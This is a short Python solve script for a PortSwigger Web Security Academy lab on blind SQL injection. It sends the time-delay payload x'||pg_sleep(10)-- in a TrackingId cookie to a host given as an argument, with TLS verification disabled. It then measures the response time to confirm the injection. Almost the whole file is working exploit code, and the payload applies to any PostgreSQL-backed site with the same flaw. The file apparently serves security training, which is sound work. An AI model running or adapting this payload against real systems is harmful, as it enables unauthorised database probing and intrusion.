#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Blind SQL injection with time delays.

Injects pg_sleep(10) into the TrackingId cookie and confirms the injection
by measuring the response time.
"""

import argparse
import time
import requests
import urllib3

urllib3.disable_warnings()


def exploit(lab_host: str, delay: int = 10) -> None:
    payload = f"x'||pg_sleep({delay})--"
    cookies = {"TrackingId": payload, "session": "dummy"}

    print(f"[*] Sending time-delay payload: {payload}")
    start = time.time()
    requests.get(f"https://{lab_host}/", cookies=cookies, verify=False, timeout=30)
    elapsed = time.time() - start

    print(f"[+] Response time: {elapsed:.1f}s")
    if elapsed >= delay:
        print("[+] Time delay confirmed — blind SQL injection proven. Lab solved.")
    else:
        print("[-] No significant delay — injection may not have worked.")


def main():
    parser = argparse.ArgumentParser(
        description="Blind SQLi time delay confirmation via pg_sleep()"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    parser.add_argument("--delay", type=int, default=10, help="Sleep duration in seconds (default: 10)")
    args = parser.parse_args()

    exploit(args.lab_host, args.delay)


if __name__ == "__main__":
    main()
